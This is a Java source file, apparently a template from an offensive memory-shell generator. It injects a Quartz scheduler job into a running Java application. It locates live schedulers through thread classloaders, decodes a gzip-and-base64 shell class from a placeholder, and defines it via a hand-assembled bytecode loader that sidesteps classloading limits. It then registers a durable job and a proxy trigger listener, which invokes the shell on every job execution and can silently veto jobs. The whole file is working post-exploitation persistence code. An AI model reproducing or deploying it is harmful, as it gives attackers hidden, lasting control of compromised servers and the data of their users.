package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Array;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.lang.invoke.MethodHandles;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Iterator;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class QuartzJobInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private String listenerName;
    private String targetJobName;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public QuartzJobInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] quartz job ready" : "[-] no active quartz Scheduler found";
        } catch (Throwable t) {
            msg = "[-] quartz inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private QuartzJobInjector(Object shell, String targetJobName, String listenerName) {
        this.shell = shell;
        this.targetJobName = targetJobName;
        this.listenerName = listenerName;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        if (method == null) return null;
        String name = method.getName();
        if ("getName".equals(name)) {
            return listenerName;
        }
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "QuartzTriggerListener[" + listenerName + "]";
        }
        if ("vetoJobExecution".equals(name) && args != null && args.length == 2) {
            Object ctx = args[1];
            if (shell != null && ctx != null) {
                shell.equals(new Object[]{"quartz", ctx});
                try {
                    Object result = ctx.getClass().getMethod("getResult", new Class[0]).invoke(ctx, new Object[0]);
                    if (result != null) {
                        return Boolean.TRUE;
                    }
                } catch (Throwable ignored) {
                }
            }
            return Boolean.FALSE;
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findQuartzClassLoader();
        if (cl == null) {
            return false;
        }
        Class<?> shellClass = loadShellClass(cl);
        Object shellInstance = shellClass.newInstance();

        Class<?> repoCls = Class.forName("org.quartz.impl.SchedulerRepository", false, cl);
        Object repo = repoCls.getMethod("getInstance", new Class[0]).invoke(null, new Object[0]);
        Object allObj = repoCls.getMethod("lookupAll", new Class[0]).invoke(repo, new Object[0]);
        if (!(allObj instanceof Collection) || ((Collection<?>) allObj).isEmpty()) {
            return false;
        }

        Class<?> jobBuilderCls = Class.forName("org.quartz.JobBuilder", false, cl);
        Class<?> jobDetailCls = Class.forName("org.quartz.JobDetail", false, cl);
        Class<?> triggerListenerCls = Class.forName("org.quartz.TriggerListener", false, cl);
        Class<?> schedulerCls = Class.forName("org.quartz.Scheduler", false, cl);
        Class<?> listenerManagerCls = Class.forName("org.quartz.ListenerManager", false, cl);

        String jobName = sanitizeJobName(getUrlPattern());
        Object jb = jobBuilderCls.getMethod("newJob", new Class[]{Class.class}).invoke(null, new Object[]{shellClass});
        jb = jb.getClass().getMethod("withIdentity", new Class[]{String.class, String.class})
                .invoke(jb, new Object[]{jobName, "DEFAULT"});
        jb = jb.getClass().getMethod("storeDurably", new Class[]{Boolean.TYPE}).invoke(jb, new Object[]{Boolean.TRUE});
        Object jobDetail = jb.getClass().getMethod("build", new Class[0]).invoke(jb, new Object[0]);

        boolean registered = false;
        Iterator<?> it = ((Collection<?>) allObj).iterator();
        while (it.hasNext()) {
            Object scheduler = it.next();
            try {
                Method addJob = schedulerCls.getMethod("addJob", new Class[]{jobDetailCls, Boolean.TYPE});
                addJob.invoke(scheduler, new Object[]{jobDetail, Boolean.TRUE});

                Object lm = schedulerCls.getMethod("getListenerManager", new Class[0])
                        .invoke(scheduler, new Object[0]);
                if (lm != null) {
                    Object listenerProxy = Proxy.newProxyInstance(cl, new Class[]{triggerListenerCls},
                            new QuartzJobInjector(shellInstance, jobName, "noone-listener-" + jobName));
                    addTriggerListener(listenerManagerCls, lm, triggerListenerCls, cl, listenerProxy);
                }
                registered = true;
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    private static void addTriggerListener(
            Class<?> listenerManagerCls,
            Object listenerManager,
            Class<?> triggerListenerCls,
            ClassLoader cl,
            Object listenerProxy) throws Exception {
        try {
            listenerManagerCls.getMethod("addTriggerListener", new Class[]{triggerListenerCls})
                    .invoke(listenerManager, new Object[]{listenerProxy});
            return;
        } catch (NoSuchMethodException ignored) {
        }
        Class<?> matcherCls = Class.forName("org.quartz.Matcher", false, cl);
        Object emptyMatchers = Array.newInstance(matcherCls, 0);
        listenerManagerCls
                .getMethod("addTriggerListener", new Class[]{triggerListenerCls, emptyMatchers.getClass()})
                .invoke(listenerManager, new Object[]{listenerProxy, emptyMatchers});
    }

    private static String sanitizeJobName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneQuartzJob";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneQuartzJob" : s;
    }

    private ClassLoader findQuartzClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasQuartz(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasQuartz(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasQuartz(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasQuartz(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasQuartz(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("org.quartz.impl.SchedulerRepository", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Class<?> loadShellClass(ClassLoader cl) throws Exception {
        try {
            return cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            return defineInChildLoader(cl, getClassName(), raw);
        }
    }

    private static int loaderSequence;

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = QuartzJobInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = QuartzJobInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader, new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
